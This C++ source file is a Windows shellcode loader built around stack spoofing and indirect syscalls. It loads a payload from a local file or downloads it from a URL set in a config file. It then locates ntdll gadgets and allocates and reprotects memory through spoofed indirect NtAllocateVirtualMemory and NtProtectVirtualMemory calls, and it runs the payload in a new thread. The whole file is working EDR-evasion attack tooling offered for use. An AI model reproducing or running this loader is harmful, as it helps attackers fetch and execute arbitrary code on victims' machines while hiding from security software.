// 3.2 Stack Spoofing + Indirect Syscalls loader
// Allocate via spoofed indirect NtAllocateVirtualMemory, copy payload,
// flip to RX via spoofed indirect NtProtectVirtualMemory, then CreateThread.
#include <windows.h>
#include <wininet.h>

#include <algorithm>
#include <cctype>
#include <cstring>
#include <fstream>
#include <iostream>
#include <string>
#include <vector>

#pragma comment(lib, "wininet.lib")

extern "C" LONG Patch(void* fn, int nArgs, void* gadget, ...);
extern "C" void SpoofNtAllocateVirtualMemory();
extern "C" void SpoofNtProtectVirtualMemory();

struct Config {
    std::string type;
    std::string path;
};

struct SpoofContext {
    PVOID Gadget;
    PVOID SyscallGadget;
    bool Ready;
};

static std::string Trim(const std::string& s) {
    size_t start = 0;
    while (start < s.size() && std::isspace(static_cast<unsigned char>(s[start]))) start++;
    size_t end = s.size();
    while (end > start && std::isspace(static_cast<unsigned char>(s[end - 1]))) end--;
    return s.substr(start, end - start);
}

static std::string ToLower(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(), [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
    return s;
}

static std::string GetModuleDir() {
    char path[MAX_PATH] = {};
    DWORD len = GetModuleFileNameA(NULL, path, MAX_PATH);
    std::string full(path, len);
    size_t pos = full.find_last_of("\\/");
    return (pos == std::string::npos) ? "." : full.substr(0, pos);
}

static std::string DirName(const std::string& path) {
    size_t pos = path.find_last_of("\\/");
    return (pos == std::string::npos) ? "." : path.substr(0, pos);
}

static bool IsAbsolutePath(const std::string& p) {
    if (p.size() >= 2 && p[1] == ':') return true;
    return !p.empty() && (p[0] == '\\' || p[0] == '/');
}

static std::string JoinPath(const std::string& dir, const std::string& file) {
    if (dir.empty() || dir == ".") return file;
    if (dir.back() == '\\' || dir.back() == '/') return dir + file;
    return dir + "\\" + file;
}

static bool FileExists(const std::string& path) {
    DWORD attrs = GetFileAttributesA(path.c_str());
    return attrs != INVALID_FILE_ATTRIBUTES && !(attrs & FILE_ATTRIBUTE_DIRECTORY);
}

static bool LoadConfig(const std::string& file, Config& cfg) {
    std::ifstream in(file);
    if (!in) return false;
    std::string line;
    while (std::getline(in, line)) {
        line = Trim(line);
        if (line.empty() || line[0] == '#' || line[0] == ';') continue;
        size_t eq = line.find('=');
        if (eq == std::string::npos) continue;
        std::string key = ToLower(Trim(line.substr(0, eq)));
        std::string value = Trim(line.substr(eq + 1));
        if (key == "type") cfg.type = ToLower(value);
        else if (key == "path") cfg.path = value;
    }
    return !cfg.type.empty() && !cfg.path.empty();
}

static bool ReadLocalFile(const std::string& path, std::vector<BYTE>& out) {
    std::ifstream in(path, std::ios::binary);
    if (!in) return false;
    in.seekg(0, std::ios::end);
    std::streamoff size = in.tellg();
    if (size <= 0) return false;
    in.seekg(0, std::ios::beg);
    out.resize(static_cast<size_t>(size));
    in.read(reinterpret_cast<char*>(out.data()), size);
    return true;
}

static bool DownloadRemote(const std::string& url, std::vector<BYTE>& out) {
    HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hInternet) return false;
    HINTERNET hUrl = InternetOpenUrlA(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD, 0);
    if (!hUrl) {
        InternetCloseHandle(hInternet);
        return false;
    }
    BYTE buf[4096];
    DWORD read = 0;
    while (InternetReadFile(hUrl, buf, sizeof(buf), &read) && read > 0) {
        out.insert(out.end(), buf, buf + read);
    }
    InternetCloseHandle(hUrl);
    InternetCloseHandle(hInternet);
    return !out.empty();
}

static bool FindPatternInModule(HMODULE hMod, const BYTE* pattern, size_t patLen, PVOID* out) {
    auto base = reinterpret_cast<BYTE*>(hMod);
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    auto sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* start = base + sec[i].VirtualAddress;
        size_t size = sec[i].Misc.VirtualSize;
        if (size < patLen) continue;
        for (size_t off = 0; off + patLen <= size; off++) {
            if (memcmp(start + off, pattern, patLen) == 0) {
                *out = start + off;
                return true;
            }
        }
    }
    return false;
}

static SpoofContext InitSpoofContext() {
    SpoofContext ctx = {NULL, NULL, false};
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) hNtdll = LoadLibraryA("ntdll.dll");
    if (!hNtdll) return ctx;

    const BYTE callR12[] = {0x41, 0xFF, 0xD4};
    const BYTE syscallRet[] = {0x0F, 0x05, 0xC3};
    PVOID gadget = NULL;
    PVOID syscallGadget = NULL;
    if (FindPatternInModule(hNtdll, callR12, sizeof(callR12), &gadget) &&
        FindPatternInModule(hNtdll, syscallRet, sizeof(syscallRet), &syscallGadget)) {
        ctx.Gadget = gadget;
        ctx.SyscallGadget = syscallGadget;
        ctx.Ready = true;
    }
    return ctx;
}

int main(int argc, char** argv) {
    std::string exeDir = GetModuleDir();
    std::string configPath;

    if (argc > 1) {
        configPath = argv[1];
    } else if (FileExists(JoinPath(exeDir, "config.conf"))) {
        configPath = JoinPath(exeDir, "config.conf");
    } else if (FileExists(JoinPath(exeDir, "..\\config.conf"))) {
        configPath = JoinPath(exeDir, "..\\config.conf");
    } else {
        std::cerr << "[-] config.conf not found" << std::endl;
        return 1;
    }

    Config cfg;
    if (!LoadConfig(configPath, cfg)) {
        std::cerr << "[-] Failed to parse config: " << configPath << std::endl;
        return 1;
    }

    std::vector<BYTE> payload;
    std::string configDir = DirName(configPath);

    if (cfg.type == "local-file") {
        std::string filePath = IsAbsolutePath(cfg.path) ? cfg.path : JoinPath(configDir, cfg.path);
        if (!ReadLocalFile(filePath, payload)) {
            std::cerr << "[-] Failed to read local file: " << filePath << std::endl;
            return 1;
        }
        std::cout << "[+] Loaded " << payload.size() << " bytes from " << filePath << std::endl;
    } else if (cfg.type == "remote-url") {
        if (!DownloadRemote(cfg.path, payload)) {
            std::cerr << "[-] Failed to download: " << cfg.path << std::endl;
            return 1;
        }
        std::cout << "[+] Downloaded " << payload.size() << " bytes from " << cfg.path << std::endl;
    } else {
        std::cerr << "[-] Unknown type in config: " << cfg.type << std::endl;
        return 1;
    }

    SpoofContext ctx = InitSpoofContext();
    if (!ctx.Ready) {
        std::cerr << "[-] Failed to locate ntdll gadgets" << std::endl;
        return 1;
    }
    std::cout << "[+] ntdll call r12 gadget at " << ctx.Gadget << std::endl;
    std::cout << "[+] ntdll syscall;ret gadget at " << ctx.SyscallGadget << std::endl;

    LPVOID execMem = NULL;
    SIZE_T allocSize = payload.size();
    LONG status = Patch(reinterpret_cast<PVOID>(&SpoofNtAllocateVirtualMemory), 7, ctx.Gadget,
                        reinterpret_cast<PVOID>(static_cast<INT_PTR>(-1)),
                        &execMem,
                        reinterpret_cast<PVOID>(static_cast<UINT_PTR>(0)),
                        &allocSize,
                        reinterpret_cast<PVOID>(static_cast<UINT_PTR>(MEM_COMMIT | MEM_RESERVE)),
                        reinterpret_cast<PVOID>(static_cast<UINT_PTR>(PAGE_READWRITE)),
                        ctx.SyscallGadget);
    if (status < 0 || !execMem) {
        std::cerr << "[-] NtAllocateVirtualMemory failed: 0x" << std::hex << status << std::endl;
        return 1;
    }
    std::cout << "[+] Allocated RW memory at " << execMem << " (" << allocSize << " bytes)" << std::endl;

    memcpy(execMem, payload.data(), payload.size());

    PVOID baseAddress = execMem;
    SIZE_T regionSize = payload.size();
    DWORD oldProtect = 0;
    status = Patch(reinterpret_cast<PVOID>(&SpoofNtProtectVirtualMemory), 6, ctx.Gadget,
                   reinterpret_cast<PVOID>(static_cast<INT_PTR>(-1)),
                   &baseAddress,
                   &regionSize,
                   reinterpret_cast<PVOID>(static_cast<UINT_PTR>(PAGE_EXECUTE_READ)),
                   &oldProtect,
                   ctx.SyscallGadget);
    if (status < 0) {
        std::cerr << "[-] NtProtectVirtualMemory failed: 0x" << std::hex << status << std::endl;
        return 1;
    }
    std::cout << "[+] NtProtectVirtualMemory(RX) succeeded (old protect=" << oldProtect << ")" << std::endl;

    DWORD threadId = 0;
    HANDLE hThread = CreateThread(NULL, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(execMem), NULL, 0, &threadId);
    if (!hThread) {
        std::cerr << "[-] CreateThread failed: " << GetLastError() << std::endl;
        return 1;
    }

    std::cout << "[+] Thread running at " << execMem << std::endl;
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    return 0;
}
